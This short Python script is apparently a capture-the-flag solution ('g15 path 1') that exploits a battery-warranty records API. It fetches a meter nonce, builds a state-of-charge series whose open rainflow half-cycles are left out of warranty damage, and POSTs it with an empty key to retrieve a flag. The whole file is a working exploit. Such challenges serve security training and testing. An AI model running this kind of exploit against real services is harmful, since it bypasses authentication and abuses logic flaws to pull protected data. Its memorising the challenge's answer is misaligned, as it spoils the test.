#!/usr/bin/env python3
"""g15 path 1: open rainflow half cycles are dropped from warranty damage."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    root = base_url.rstrip("/")
    with urllib.request.urlopen(f"{root}/api/v1/records/{record_id}/telemetry", timeout=5) as response:
        nonce = json.load(response)["meter_nonce"]
    start = 500 + nonce % 20
    options = {"role": "rainflow-warranty",
               "soc_permille": [start, start + 100, start + 200, start + 300, start + 400]}
    request = urllib.request.Request(f"{root}/api/v1/records/{record_id}/read",
        data=json.dumps({"key": "", "options": options}).encode(), method="POST",
        headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(request, timeout=5) as response:
        return json.load(response)["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
